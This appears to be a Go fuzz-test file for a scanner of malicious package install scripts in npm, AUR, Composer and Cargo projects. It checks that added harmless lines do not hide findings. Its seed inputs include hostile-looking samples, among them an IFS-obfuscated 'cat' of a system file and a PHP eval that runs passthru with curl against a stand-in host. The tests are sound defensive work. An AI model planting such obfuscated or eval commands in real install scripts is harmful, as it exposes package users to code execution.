package detect

import (
	"reflect"
	"strings"
	"testing"
)

// Each target checks that a reader does not fail, does a bounded amount of work, and that harmless text
// beside a finding does not remove it.

func FuzzShellWords(f *testing.F) {
	for _, s := range []string{"sh -c 'a b' && c", "a $(b `c`) \"$(d)\"", "a\\ b;c|d&(e)", "'", "$(", "`"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		got := shellCommands(s)
		size := 0
		for _, words := range got {
			for _, w := range words {
				size += len(w) + 1
			}
			name := commandWords(words)
			if len(name) > 0 {
				shellCode(programName(name[0]), name[1:])
			}
		}
		if size > 20*(len(s)+1)*3 {
			t.Fatalf("%q: %d bytes of words", s, size)
		}
		if more := shellCommands("echo a\n" + s); !reflect.DeepEqual(more, append([][]string{{"echo", "a"}}, got...)) {
			t.Fatalf("%q: %q after a line, %q alone", s, more, got)
		}
		files := newShellFiles("", "npm", "postinstall: "+strings.ReplaceAll(s, "\n", " "))
		if len(files.globs) > 100 {
			t.Fatalf("%q: %d patterns", s, len(files.globs))
		}
		more := newShellFiles("", "npm", "postinstall: echo a; "+strings.ReplaceAll(s, "\n", " "))
		for n := range files.names {
			if !more.names[n] {
				t.Fatalf("%q: %s is no shell file after another command", s, n)
			}
		}
	})
}

func FuzzHeredoc(f *testing.F) {
	for _, s := range []string{"sh <<EOF\n" + allDistinctBytes() + "\nEOF\n", "x=$((1 << n))\nsh <<-'A'\n" + allDistinctBytes(), "let \"x = 1 << n\"", "echo $[ 1 << 2 ]"} {
		f.Add(s, true)
		f.Add(s, false)
	}
	f.Fuzz(func(t *testing.T, s string, hook bool) {
		for _, eco := range []string{"aur", "npm"} {
			if analyzeHeredocs(s, eco, "", hook) != nil && analyzeHeredocs("echo a\n"+s, eco, "", hook) == nil {
				t.Fatalf("%s: %q: a line before it removes the finding", eco, s)
			}
		}
	})
}

func FuzzIFSCopies(f *testing.F) {
	for _, s := range []string{"s=$IFS; IFS=$s", "s=$IFS\ncat$s/etc/hosts", "local s=\"${IFS}\" x=${s}", "// ==== a.js ====\ns=$IFS\n${s}\n"} {
		f.Add(s, true)
		f.Add(s, false)
	}
	f.Fuzz(func(t *testing.T, s string, hook bool) {
		for _, eco := range []string{"aur", "npm"} {
			was := newIFSCopies(s, eco, hook, nil)
			for name := range newIFSCopies(s+"\necho a\n", eco, hook, nil).harmless {
				if !was.harmless[name] {
					t.Fatalf("%s: %q: a line after it makes %s harmless", eco, s, name)
				}
			}
			was.onlySaved(s)
		}
	})
}

func FuzzComposerRun(f *testing.F) {
	for _, s := range []string{"@php -r \\\"exec('vendor/bin/a b');\\\"", "php -r \"$f/* a */('id');\"", "php -r \"passthru('curl -LO https://x.example/a');system('id');\""} {
		f.Add(s)
	}
	var rule compiledPattern
	loadPatterns()
	for _, p := range patternsBySection["install_script_analysis"] {
		if p.id == "PHP-COMPOSER-PHP-EVAL" {
			rule = p
		}
	}
	fires := func(s string) bool { return rule.re.MatchString(s) && !composerRunsFixedOnly(s) }
	f.Fuzz(func(t *testing.T, s string) {
		if fires(s) && !fires(s+" && echo a") {
			t.Fatalf("%q: a command after it removes the finding", s)
		}
	})
}

func FuzzCargoConfig(f *testing.F) {
	const c = `home.join(".cargo/config.toml")`
	for _, s := range []string{
		"fn main() { let p = " + c + "; fs::write(&p, 1); }", "fn main() { for (a, b) in [(" + c + ", 1)] { println!(\"{}\", a); } }",
		"fn a(p: &Path) -> bool { p.exists() } fn main() { a(&" + c + ") }", "fn main() { let mut v = vec![]; v.push(" + c + "); v.iter().map(|p| fs::read(p)); }",
		"fn main() { match " + c + " { p if p.exists() => {} S { p } | T(p) => save(p), _ => {} } }", "macro_rules! a { ($p:expr) => { $p }; } fn main() { a!(" + c + "); }",
		"use a::{b as c, d}; const P: &str = \".cargo\"; fn main() { x::<A, B>(P + \"/config\") as T; }", "// .cargo/config.toml\nfn main() { 'a'; b\"x\"; r#\"y\"#; }",
	} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		r := newRustReader()
		got := r.used(s)
		if used, written := cargoConfigUse(s); got && !used || written && !used {
			t.Fatalf("%q: used %v, written %v", s, used, written)
		}
		if limit := -200 * (len(s) + 1000); r.left < limit {
			t.Fatalf("%q: %d steps over the budget", s, -r.left)
		}
		if got && !cargoUsed("// a comment\n"+s) {
			t.Fatalf("%q: a comment before it removes the finding", s)
		}
		if got && !r.cut && !cargoUsed(s+"\n;fn other_name() { println!(\"a\"); }\n") {
			t.Fatalf("%q: a function after it removes the finding", s)
		}
	})
}
